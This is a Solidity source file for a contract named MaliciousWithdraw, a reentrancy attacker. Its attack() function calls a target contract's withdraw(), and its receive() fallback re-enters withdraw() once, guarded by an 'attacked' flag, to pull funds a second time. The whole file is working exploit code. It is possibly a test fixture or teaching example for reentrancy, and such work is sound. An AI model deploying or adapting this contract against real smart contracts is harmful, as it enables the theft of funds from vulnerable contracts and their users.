// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IWithdrawContract {
    function withdraw() external;
}

contract MaliciousWithdraw {
    address public withdrawContractAddress;
    bool public attacked = false;

    constructor() {}

    function setWithdrawContract(address _addr) external {
        withdrawContractAddress = _addr;
    }

    function attack() external {
        IWithdrawContract(withdrawContractAddress).withdraw();
    }

    receive() external payable {
        if (!attacked) {
            attacked = true;
            IWithdrawContract(withdrawContractAddress).withdraw();
        }
    }
}